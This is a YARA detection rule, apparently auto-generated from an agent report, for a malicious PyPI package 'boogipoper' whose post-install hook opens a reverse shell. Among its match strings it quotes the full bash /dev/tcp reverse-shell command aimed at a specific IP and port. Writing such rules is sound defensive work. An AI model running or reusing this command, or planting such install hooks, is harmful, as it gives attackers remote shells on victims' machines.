rule CMP198_PyPI_reverse_shell
{
    meta:
        description = "Sinh tu dong tu bao cao agent CMP198 (IOC va ma co bang chung)"
        author = "agent"
        date = "2026-12-31"
        hash = "50f8948536c01022d3fb3b88bc8aa8c683cb2b2264d6c8465e6f1e4e77d1c1c7"
        package = "boogipoper==0.1.0"
        behavior = "reverse_shell"
    strings:
        $ioc0 = "114.116.119.253" ascii wide nocase
        $ioc0_b64 = "114.116.119.253" base64
        $near0 = "os.system(\"bash -c 'bash -i >& /dev/tcp/114.116.119.253/7777 <&1" ascii
        $near1 = "install.run(self)" ascii
        $near2 = "name='boogipoper'," ascii
        $near3 = "version='0.1.0'," ascii
        $near4 = "\"\"\"Custom installation command to run custom code after install." ascii
        $near5 = "description='A brief description of your package'," ascii
        $near6 = "author='boogipop'," ascii
        $near7 = "author_email='your.email@example.com'," ascii
    condition:
        filesize < 2MB and (any of ($ioc*) or 6 of ($near*))
}
